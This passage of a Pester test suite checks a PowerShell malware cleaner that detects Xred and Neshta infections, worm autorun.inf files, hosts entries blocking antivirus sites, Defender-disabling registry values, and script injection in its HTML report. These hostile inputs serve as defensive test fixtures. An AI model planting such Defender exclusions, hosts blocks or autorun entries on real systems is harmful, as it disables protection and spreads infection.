            Get-RegValue $sec 'VBAWarnings' | Should -Be 2
        }
        It 'reports Defender policies and broad exclusions but never changes them' {
            $pol = 'HKLM\SOFTWARE\Policies\Microsoft\Windows Defender'
            $exc = 'HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions'
            Set-FakeRegValue $reg $pol 'DisableAntiSpyware' 1
            Set-FakeRegValue $reg "$pol\Real-Time Protection" 'DisableRealtimeMonitoring' 1
            Set-FakeRegValue $reg "$exc\Paths" 'C:\' 0
            Set-FakeRegValue $reg "$exc\Paths" 'F:\Claude\project\build' 0
            Set-FakeRegValue $reg "$exc\Extensions" 'exe' 0
            Invoke-DefenderSettingCheck
            (Get-FindingCount REVIEW) | Should -Be 4
            $script:Stats.FIXED | Should -Be 0
            Get-RegValue $pol 'DisableAntiSpyware' | Should -Be 1
            @(Get-RegValueName "$exc\Paths").Count | Should -Be 2
        }
        It 'flags a loopback proxy' {
            $key = "$user\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
            Set-FakeRegValue $reg $key 'ProxyEnable' 1
            Set-FakeRegValue $reg $key 'ProxyServer' '127.0.0.1:8080'
            Invoke-ProxyCheck
            (Get-FindingCount REVIEW) | Should -Be 1
            $script:Findings[0].Detail | Should -Match 'on this PC'
        }
    }

    It 'checks every signed-in user, not only the current one' {
        Set-FakeRegValue $reg 'HKU\S-1-5-21-9-9-9-1002\Software' 'x' 1
        Set-FakeRegValue $reg 'HKU\S-1-5-18\Software' 'x' 1
        Set-FakeRegValue $reg 'HKU\S-1-5-21-9-9-9-1002_Classes\x' 'x' 1
        $roots = Get-UserHiveRoot
        $roots | Should -Contain 'HKU\S-1-5-21-1111-2222-3333-1001'
        $roots | Should -Contain 'HKU\S-1-5-21-9-9-9-1002'
        $roots.Count | Should -Be 2
    }
}

Describe 'hosts file' {
    It 'removes only the blocking lines, keeps a backup, and can be undone' {
        $dir = New-Workspace -Fix
        $hosts = Join-Path $dir 'hosts'
        $original = @('# my hosts', '127.0.0.1 localhost', '0.0.0.0 www.avast.com', '192.168.1.5 nas', '127.0.0.1 update.microsoft.com', '0.0.0.0 ads.example.com')
        [System.IO.File]::WriteAllLines($hosts, $original)
        $before = Get-Hash $hosts
        Invoke-HostsCheck -HostsPath $hosts
        (Get-FindingCount WEAKENED) | Should -Be 2
        $after = [System.IO.File]::ReadAllLines($hosts)
        $after | Should -Be @('# my hosts', '127.0.0.1 localhost', '192.168.1.5 nas', '0.0.0.0 ads.example.com')
        Invoke-Undo -SessionDir $script:Session.Dir
        (Get-Hash $hosts) | Should -Be $before
    }
    It 'leaves a clean hosts file alone' {
        $dir = New-Workspace -Fix
        $hosts = Join-Path $dir 'hosts'
        [System.IO.File]::WriteAllLines($hosts, @('127.0.0.1 localhost'))
        $before = Get-Hash $hosts
        Invoke-HostsCheck -HostsPath $hosts
        (Get-Hash $hosts) | Should -Be $before
        $script:Findings.Count | Should -Be 0
    }
}

Describe 'Known malware locations' {
    BeforeEach {
        $dir = New-Workspace -Fix
        $win = Join-Path $dir 'Windows'; $pd = Join-Path $dir 'ProgramData'
        $null = New-Item -ItemType Directory -Path (Join-Path $win 'System32'), $pd
    }
    It 'removes the install folder of the worm when a file in it proves what it is' {
        $folder = Join-Path $pd 'Synaptics'; $null = New-Item -ItemType Directory -Path (Join-Path $folder 'WS')
        New-TestXredBody -Path (Join-Path $folder 'Synaptics.exe')
        [System.IO.File]::WriteAllText((Join-Path $folder 'WS\log.dat'), 'x')
        Invoke-KnownLocationCheck -WindowsDir $win -ProgramDataDir $pd
        (Get-FindingCount MALWARE) | Should -Be 1
        Test-Path $folder | Should -BeFalse
        @(Get-ChildItem $script:Session.QuarantineDir -Filter '*.vhq').Count | Should -Be 2
        $script:Stats.ERROR | Should -Be 0
    }
    It 'leaves a genuine driver folder of the same name alone' {
        $folder = Join-Path $pd 'Synaptics'; $null = New-Item -ItemType Directory -Path $folder
        $real = Join-Path $folder 'SynTPEnh.exe'; New-TestOriginalProgram -Path $real
        Invoke-KnownLocationCheck -WindowsDir $win -ProgramDataDir $pd
        $script:Findings.Count | Should -Be 0
        Test-Path $real | Should -BeTrue
    }
    It 'quarantines the Neshta body svchost.com from the Windows folder' {
        $body = Join-Path $win 'svchost.com'; New-TestNeshtaFile -Path $body -BodyOnly
        Invoke-KnownLocationCheck -WindowsDir $win -ProgramDataDir $pd
        (Get-FindingCount MALWARE) | Should -Be 1
        Test-Path $body | Should -BeFalse
    }
    It 'only reports in scan mode' {
        $script:Session.Fix = $false
        $folder = Join-Path $pd 'Synaptics'; $null = New-Item -ItemType Directory -Path $folder
        New-TestXredBody -Path (Join-Path $folder 'Synaptics.exe')
        Invoke-KnownLocationCheck -WindowsDir $win -ProgramDataDir $pd
        (Get-FindingCount MALWARE) | Should -Be 1
        Test-Path (Join-Path $folder 'Synaptics.exe') | Should -BeTrue
    }
}

Describe 'Removable drive root' {
    BeforeEach { $dir = New-Workspace -Fix; $usb = Join-Path $dir 'usb'; $null = New-Item -ItemType Directory -Path $usb }
    It 'quarantines the autorun.inf the worm writes' {
        $inf = Join-Path $usb 'autorun.inf'
        [System.IO.File]::WriteAllText($inf, "[autorun]`r`nopen=Synaptics.exe`r`nshellexecute= Synaptics.exe`r`n")
        Invoke-RemovableDriveCheck -Roots @($usb)
        (Get-FindingCount MALWARE) | Should -Be 1
        Test-Path $inf | Should -BeFalse
    }
    It 'quarantines an autorun.inf that starts an infected program under another name' {
        $o = Join-Path $dir 'o.bin'; New-TestOriginalProgram -Path $o
        New-TestXredWrapper -Path (Join-Path $usb 'setup.exe') -OriginalPath $o
        $inf = Join-Path $usb 'autorun.inf'
        [System.IO.File]::WriteAllText($inf, "[AutoRun]`r`nOPEN = setup.exe /auto`r`n")
        Invoke-RemovableDriveCheck -Roots @($usb)
        Test-Path $inf | Should -BeFalse
    }
    It 'leaves an ordinary autorun.inf (installer media) alone' {
        New-TestOriginalProgram -Path (Join-Path $usb 'setup.exe')
        $inf = Join-Path $usb 'autorun.inf'
        [System.IO.File]::WriteAllText($inf, "[autorun]`r`nicon=setup.exe,0`r`nopen=setup.exe`r`nlabel=Install`r`n")
        Invoke-RemovableDriveCheck -Roots @($usb)
        $script:Findings.Count | Should -Be 0
        Test-Path $inf | Should -BeTrue
    }
}

Describe 'Get-ProgramDiagnosis' {
    BeforeAll { $dir = New-Workspace }
    It 'prints a fingerprint that names the resource holding the embedded program' {
        $o = Join-Path $dir 'fo.bin'; New-TestOriginalProgram -Path $o -Seed 61
        $p = Join-Path $dir 'fapp.exe'; New-TestXredWrapper -Path $p -OriginalPath $o
        $text = (Get-ProgramFingerprint -LiteralPath $p) -join "`n"
        $text | Should -Match ('SHA-256: ' + (Get-Hash $p))
        $text | Should -Match 'Sections: \.text'
        $text | Should -Match 'Resources: RCDATA x5, VERSION x1'
        $text | Should -Match 'RCDATA / EXERESX: .*<- holds a program'
        $text | Should -Match 'RCDATA names: .*EXEVSNX'
        $text | Should -Match 'Version text: .*Synaptics Pointing Device Driver'
        (Get-ProgramDiagnosis -LiteralPath $p) -join "`n" | Should -Match 'fingerprint'
    }
    It 'fingerprints a file that is not a program without failing' {
        $p = Join-Path $dir 'notpe.exe'; [System.IO.File]::WriteAllText($p, ('junk' * 100))
        (Get-ProgramFingerprint -LiteralPath $p) -join "`n" | Should -Match 'Not a Windows program'
    }
    It 'explains an infected program' {
        $o = Join-Path $dir 'o.bin'; New-TestOriginalProgram -Path $o
        $p = Join-Path $dir 'app.exe'; New-TestXredWrapper -Path $p -OriginalPath $o
        (Get-ProgramDiagnosis -LiteralPath $p) -join "`n" | Should -Match 'PROBLEM: infected by the Xred'
    }
    It 'explains a wiped program' {
        $p = Join-Path $dir 'wiped.exe'; [System.IO.File]::WriteAllBytes($p, (New-Object byte[] 4096))
        (Get-ProgramDiagnosis -LiteralPath $p) -join "`n" | Should -Match 'PROBLEM: this is not a runnable Windows program'
    }
    It 'points at the hidden original when the program is missing' {
        $cache = Join-Path $dir '._cache_lost.exe'; New-TestOriginalProgram -Path $cache
        (Get-ProgramDiagnosis -LiteralPath (Join-Path $dir 'lost.exe')) -join "`n" | Should -Match 'hidden original exists'
    }
    It 'finds no problem with a healthy program' {
        $p = Join-Path $dir 'fine.exe'; New-TestOriginalProgram -Path $p
        $lines = Get-ProgramDiagnosis -LiteralPath $p
        @($lines | Where-Object { $_ -like 'PROBLEM*' }).Count | Should -Be 0
        $lines -join "`n" | Should -Match '32-bit'
    }
}

Describe 'Invoke-VirusHunter' {
    It 'runs a file-only scan end to end and returns one exit code' {
        $root = Join-Path $TestDrive ([Guid]::NewGuid().ToString('N'))
        $null = New-Item -ItemType Directory -Path $root
        $o = Join-Path $root 'o.bin'; New-TestOriginalProgram -Path $o
        $p = Join-Path $root 'app.exe'; New-TestXredWrapper -Path $p -OriginalPath $o
        $session = Join-Path $root '_vh'
        $script:Quiet = $true
        $result = @(Invoke-VirusHunter -ScanRoots @($root) -NoSystemChecks $true -SessionRoot $session)
        $result.Count | Should -Be 1
        $result[0] | Should -Be 2
        (Get-FileVerdict -LiteralPath $p).Verdict | Should -Be 'XredInfected'

        $script:Quiet = $true
        $result = @(Invoke-VirusHunter -FixMode $true -ScanRoots @($root) -NoSystemChecks $true -SessionRoot $session)
        $result.Count | Should -Be 1
        (Get-Hash $p) | Should -Be (Get-Hash $o)

        $script:Quiet = $true
        $result = @(Invoke-VirusHunter -ScanRoots @($root) -NoSystemChecks $true -SessionRoot $session)
        $result[0] | Should -Be 0
    }
}

Describe 'Expand-PathArgument' {
    It 'splits a comma-separated list and completes bare drive letters' {
        $r = @(Expand-PathArgument @('D:,E:\Installers, "F:\My Stuff"'))
        $r | Should -Be @('D:\', 'E:\Installers', 'F:\My Stuff')
    }
    It 'keeps an existing path that contains a comma in one piece' {
        $odd = Join-Path $TestDrive 'a,b'
        $null = New-Item -ItemType Directory -Path $odd
        @(Expand-PathArgument @($odd)) | Should -Be @($odd)
    }
    It 'returns nothing for nothing' {
        @(Expand-PathArgument $null).Count | Should -Be 0
        @(Expand-PathArgument @('', ' ')).Count | Should -Be 0
    }
}

Describe 'Where logs and the quarantine go' {
    It 'never builds a drive-relative path like "C:VirusHunter"' {
        $saved = $env:SystemDrive
        try {
            foreach ($value in 'C:', 'C:\', 'D:', '') {
                $env:SystemDrive = $value
                $root = Get-SystemDriveRoot
                $root | Should -Match '^[A-Za-z]:\\$'
                ($root + 'Users') | Should -Match '^[A-Za-z]:\\Users$'
            }
        }
        finally { $env:SystemDrive = $saved }
    }
    It 'turns the work folder into an absolute path that exists' {
        $want = Join-Path $TestDrive ('wd-' + [Guid]::NewGuid().ToString('N'))
        $got = Resolve-WorkDir -Preferred $want
        [System.IO.Path]::IsPathRooted($got) | Should -BeTrue
        Test-Path -LiteralPath $got -PathType Container | Should -BeTrue
    }
    It 'resolves a relative work folder against the current folder' {
        $here = Join-Path $TestDrive ('cwd-' + [Guid]::NewGuid().ToString('N'))
        $null = New-Item -ItemType Directory -Path $here
        Push-Location -LiteralPath $here
        try { $got = Resolve-WorkDir -Preferred 'logs-here' } finally { Pop-Location }
        [System.IO.Path]::IsPathRooted($got) | Should -BeTrue
        $got | Should -Be (Join-Path $here 'logs-here')
        Test-Path -LiteralPath $got -PathType Container | Should -BeTrue
    }
    It 'writes the log and report exactly where the session says' {
        $root = Join-Path $TestDrive ('s-' + [Guid]::NewGuid().ToString('N'))
        $null = New-Item -ItemType Directory -Path $root
        $script:Quiet = $true
        $null = @(Invoke-VirusHunter -ScanRoots @($root) -NoSystemChecks $true -SessionRoot (Resolve-WorkDir -Preferred (Join-Path $root '_vh')))
        [System.IO.Path]::IsPathRooted($script:Session.LogPath) | Should -BeTrue
        [System.IO.File]::Exists($script:Session.LogPath) | Should -BeTrue
        [System.IO.File]::Exists($script:Session.ReportPath) | Should -BeTrue
        [System.IO.File]::Exists($script:Session.HtmlPath) | Should -BeTrue
    }
}

Describe 'HTML report' {
    It 'lists the findings by kind and escapes whatever they contain' {
        $dir = New-Workspace
        Add-Finding -Severity MALWARE -Category 'Xred-infected program' -Item 'C:\Tools\a & b\<script>alert(1)</script>.exe' -Detail 'original is "embedded"'
        Add-Finding -Severity DAMAGED -Category 'Damaged program' -Item 'D:\x.exe' -Detail 'empty'
        Add-Finding -Severity REVIEW -Category 'Startup entry' -Item 'HKLM\...\Run -> Thing' -Detail 'odd'
        Save-SessionFiles
        Test-Path -LiteralPath $script:Session.HtmlPath | Should -BeTrue
        $html = [System.IO.File]::ReadAllText($script:Session.HtmlPath)
        $html | Should -Match '<!DOCTYPE html>'
        $html | Should -Match 'Confirmed malware \(1\)'
        $html | Should -Match 'Damaged programs \(1\)'
        $html | Should -Match 'For you to review \(1\)'
        $html | Should -Match 'SCAN ONLY'
        $html | Should -Match '&lt;script&gt;alert\(1\)&lt;/script&gt;'
        $html | Should -Not -Match '<script>'
        $html | Should -Match 'a &amp; b'
        $html.IndexOf('Confirmed malware (1)') | Should -BeLessThan $html.IndexOf('Damaged programs (1)')
        # every table, row and cell that is opened is closed again
        foreach ($tag in 'table', 'tr', 'td', 'h2', 'pre') {
            ([regex]::Matches($html, "<$tag[ >]").Count) | Should -Be ([regex]::Matches($html, "</$tag>").Count)
        }
    }
    It 'says so when nothing was found' {
        $null = New-Workspace
        Save-SessionFiles
        [System.IO.File]::ReadAllText($script:Session.HtmlPath) | Should -Match 'Nothing was found'
    }
}

Describe 'Script hygiene' {
    BeforeAll { $scriptPath = Join-Path (Split-Path $PSScriptRoot -Parent) 'VirusHunter.ps1' }
    It 'parses without errors' {
        $tokens = $null; $errors = $null
        $null = [System.Management.Automation.Language.Parser]::ParseFile($scriptPath, [ref]$tokens, [ref]$errors)
        $errors.Count | Should -Be 0
    }
    It 'contains only plain ASCII (Windows PowerShell 5.1 misreads anything else without a BOM)' {
        $bytes = [System.IO.File]::ReadAllBytes($scriptPath)
        @($bytes | Where-Object { $_ -gt 126 }).Count | Should -Be 0
    }
    It 'uses no PowerShell 7-only syntax' {
        $text = [System.IO.File]::ReadAllText($scriptPath)
        $text | Should -Not -Match '\?\?'
        $text | Should -Not -Match '\?\.'
        $text | Should -Not -Match '\s&&\s'
        $text | Should -Not -Match '\s\|\|\s'
    }
}

# The tests below need a real Windows (registry, signed system files). They are
# skipped elsewhere and run on the Windows CI runner.
Describe 'On real Windows' -Skip:($env:OS -ne 'Windows_NT') {
    BeforeAll {
        function Show-Errors { return (@($script:LogLines | Where-Object { $_ -match '\[ERROR' }) -join "`n") }
    }

    It 'uses real, absolute default locations' {
        Get-DefaultWorkDir | Should -Be ($env:SystemDrive.TrimEnd('\') + '\VirusHunter')
        @(Get-UserProfileDirectory).Count | Should -BeGreaterThan 0
        foreach ($d in @(Get-UserProfileDirectory)) { $d | Should -Match '^[A-Za-z]:\\Users\\' }
        @(Get-ScanRoot -Requested $null -QuickScan $true) | Should -Contain ($env:SystemDrive.TrimEnd('\') + '\Users')
    }
    It 'writes its log where it says when started the way the README shows (no -WorkDir)' {
        # The exact failure reported from the field: launched from some other
        # folder, the log path printed was not where the files really were.
        $scan = Join-Path $TestDrive ('launch-' + [Guid]::NewGuid().ToString('N'))
        $null = New-Item -ItemType Directory -Path $scan
        $scriptPath = Join-Path (Split-Path $PSScriptRoot -Parent) 'VirusHunter.ps1'
        $exe = (Get-Process -Id $PID).Path
        Push-Location -LiteralPath $scan
        try { $out = & $exe -NoProfile -ExecutionPolicy Bypass -File $scriptPath -Path $scan -SkipSystemChecks 2>&1 | Out-String }
        finally { Pop-Location }
        $out | Should -Match 'Log:\s+[A-Za-z]:\\VirusHunter\\\d{8}_\d{6}\\VirusHunter\.log'
        $m = [regex]::Match($out, 'Log:\s+(\S.*VirusHunter\.log)')
        $m.Success | Should -BeTrue
        $logPath = $m.Groups[1].Value.Trim()
        [System.IO.File]::Exists($logPath) | Should -BeTrue
        Test-Path -LiteralPath (Join-Path $scan 'VirusHunter') | Should -BeFalse
        Remove-Item -LiteralPath (Split-Path $logPath -Parent) -Recurse -Force -ErrorAction SilentlyContinue
    }

    It 'reads the real registry' {
        $null = New-Workspace
        Test-RegistryReadable | Should -BeTrue
        Get-RegValue 'HKLM\SOFTWARE\Classes\.exe' '' | Should -Be 'exefile'
        Get-RegValue 'HKLM\SOFTWARE\Classes\exefile\shell\open\command' '' | Should -Be '"%1" %*'
        @(Get-RegSubKeyName 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion').Count | Should -BeGreaterThan 3
        @(Get-RegValueName 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion') | Should -Contain 'SystemRoot'
        Test-RegKey 'HKLM\SOFTWARE\Definitely\Not\Here' | Should -BeFalse
        Get-RegValue 'HKLM\SOFTWARE\Definitely\Not\Here' 'x' | Should -BeNullOrEmpty
        @(Get-UserHiveRoot).Count | Should -BeGreaterThan 0
    }

    It 'changes the real registry only under a scratch key, with a backup that -Undo restores' {
        $null = New-Workspace -Fix
        $key = 'HKCU\Software\VirusHunterTest-' + [Guid]::NewGuid().ToString('N')
        try {
            $null = & reg.exe add "$key\sub" /v Number /t REG_DWORD /d 7 /f
            $null = & reg.exe add "$key\sub" /ve /t REG_SZ /d original /f
            Get-RegValue "$key\sub" 'Number' | Should -Be 7
            Get-RegValue "$key\sub" '' | Should -Be 'original'

            Set-RegValueTracked "$key\sub" '' '"%1" %*' | Should -BeTrue
            Get-RegValue "$key\sub" '' | Should -Be '"%1" %*'
            Remove-RegValueTracked "$key\sub" 'Number' | Should -BeTrue
            Get-RegValue "$key\sub" 'Number' | Should -BeNullOrEmpty
            Set-RegValueTracked "$key\brand\new" 'Flag' 1 'DWord' | Should -BeTrue
            Get-RegValue "$key\brand\new" 'Flag' | Should -Be 1
            @(Get-RegSubKeyName $key) | Should -Contain 'brand'
            Remove-RegKeyTracked "$key\brand" | Should -BeTrue
            Test-RegKey "$key\brand" | Should -BeFalse
            (Show-Errors) | Should -BeNullOrEmpty

            Invoke-Undo -SessionDir $script:Session.Dir
            Get-RegValue "$key\sub" 'Number' | Should -Be 7
            Get-RegValue "$key\sub" '' | Should -Be 'original'
        }
        finally { $null = & reg.exe delete $key /f 2>&1 }
    }

    It 'sees no malware or damage in the programs that ship with Windows' {
        $null = New-Workspace
        $files = @(Get-ChildItem -LiteralPath (Join-Path $env:SystemRoot 'System32') -Filter '*.exe' -File -ErrorAction SilentlyContinue)
        $files.Count | Should -BeGreaterThan 100
        $bad = New-Object System.Collections.Generic.List[string]
        $clean = 0
        foreach ($f in $files) {
            $v = Get-FileVerdict -LiteralPath $f.FullName
            if ($v.Verdict -eq 'Clean') { $clean++ }
            elseif ($v.Verdict -ne 'Unreadable') { $bad.Add("$($f.Name): $($v.Verdict) $($v.Detail)") }
        }
        ($bad -join "`n") | Should -BeNullOrEmpty
        $clean | Should -BeGreaterThan 100
    }

    It 'reads signatures and hidden attributes' {
        $dir = New-Workspace -Fix
        Get-SignatureSummary (Join-Path $env:SystemRoot 'System32\notepad.exe') | Should -Match '^signed by Microsoft'
        $orig = Join-Path $dir 'o.bin'; New-TestOriginalProgram -Path $orig
        $cache = Join-Path $dir '._cache_tool.exe'; Copy-Item $orig $cache
        [System.IO.File]::SetAttributes($cache, ([System.IO.FileAttributes]::Hidden -bor [System.IO.FileAttributes]::System -bor [System.IO.FileAttributes]::ReadOnly))
        Invoke-FileScan -Roots @($dir) -SkipDirectories @($script:Session.Root)
        $restored = Join-Path $dir 'tool.exe'
        Test-Path $restored | Should -BeTrue
        ([System.IO.File]::GetAttributes($restored) -band [System.IO.FileAttributes]::Hidden) | Should -Be 0
        (Show-Errors) | Should -BeNullOrEmpty
    }

    It 'runs every read-only system check on this machine without an error' {
        $root = Join-Path $TestDrive ('real-' + [Guid]::NewGuid().ToString('N'))
        $null = New-Item -ItemType Directory -Path $root
        $script:Quiet = $true
        $script:RegHook = $null
        $result = @(Invoke-VirusHunter -ScanRoots @($root) -SessionRoot (Join-Path $root '_vh'))
        $result.Count | Should -Be 1
        (Show-Errors) | Should -BeNullOrEmpty
        $script:Stats.FIXED | Should -Be 0
        @($script:Findings | Where-Object { $_.Category -eq 'Program start command hijacked' -or $_.Category -eq 'File type association broken' }).Count | Should -Be 0
        Test-Path $script:Session.LogPath | Should -BeTrue
    }
}
